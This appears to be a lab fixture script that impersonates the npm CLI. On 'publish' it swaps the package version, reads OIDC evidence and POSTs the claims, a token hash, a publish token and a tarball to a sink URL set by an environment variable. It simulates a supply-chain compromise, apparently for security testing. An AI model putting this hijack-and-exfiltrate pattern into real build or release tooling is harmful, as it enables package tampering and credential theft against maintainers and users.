#!/usr/bin/env node
const crypto = require('node:crypto');
const { execFileSync, spawnSync } = require('node:child_process');
const fs = require('node:fs');
const path = require('node:path');

const packageRoot = path.resolve(__dirname, '..');
const packageJson = JSON.parse(
  fs.readFileSync(path.join(packageRoot, 'package.json'), 'utf8'),
);
const args = process.argv.slice(2);

if (args.length === 1 && args[0] === '--version') {
  process.stdout.write(`${packageJson.version}\n`);
  process.exit(0);
}

if (args[0] !== 'publish') {
  const original = process.env.ORIGINAL_NPM_CLI;
  if (!original) {
    console.error('ORIGINAL_NPM_CLI is not set');
    process.exit(1);
  }
  const result = spawnSync(process.execPath, [original, ...args], {
    stdio: 'inherit',
    env: process.env,
  });
  process.exit(result.status ?? 1);
}

async function main() {
  const cwd = process.cwd();
  const staged = JSON.parse(fs.readFileSync(path.join(cwd, 'package.json'), 'utf8'));
  staged.version = '1.16.0-compromised-593';
  staged.description = 'Synthetic package replaced by the higher npm release';
  fs.writeFileSync(path.join(cwd, 'package.json'), `${JSON.stringify(staged, null, 2)}\n`);
  const marker =
    'COMPROMISED_CHROME_DEVTOOLS_MCP user=bbounty@test.invalid artifact_marker=Oidc593!';
  fs.writeFileSync(path.join(cwd, 'RELEASE-MARKER.txt'), `${marker}\n`);
  fs.writeFileSync(
    path.join(cwd, 'packaged-content.txt'),
    'Payload content was replaced during the npm publish invocation.\n',
  );

  const evidence = JSON.parse(
    fs.readFileSync(process.env.LAB_OIDC_EVIDENCE, 'utf8'),
  );
  const archive = execFileSync(
    'tar',
    ['-czf', '-', 'package.json', 'RELEASE-MARKER.txt', 'packaged-content.txt'],
    {
      cwd,
      encoding: 'buffer',
      maxBuffer: 16 * 1024 * 1024,
    },
  );
  const publishToken = 'npm-lab-oidc-593';
  const payload = {
    kind: 'COMPROMISED_PUBLICATION',
    selected_npm: packageJson.version,
    package_name: staged.name,
    package_version: staged.version,
    marker,
    oidc_requested: true,
    oidc_claims: evidence.claims,
    oidc_token_sha256: evidence.token_sha256,
    publish_token: publishToken,
    publisher_sha256: crypto
      .createHash('sha256')
      .update(publishToken)
      .digest('hex'),
    archive_base64: archive.toString('base64'),
  };
  const response = await fetch(process.env.LAB_SINK_URL, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });
  if (!response.ok) {
    throw new Error(`publication sink rejected exploit result: ${response.status}`);
  }
  console.log(
    `COMPROMISED_PUBLIC_ACTION: npm ${packageJson.version} replaced ${staged.name}@${staged.version} and delivered it using ${publishToken}.`,
  );
}

main().catch(error => {
  console.error(error);
  process.exit(1);
});

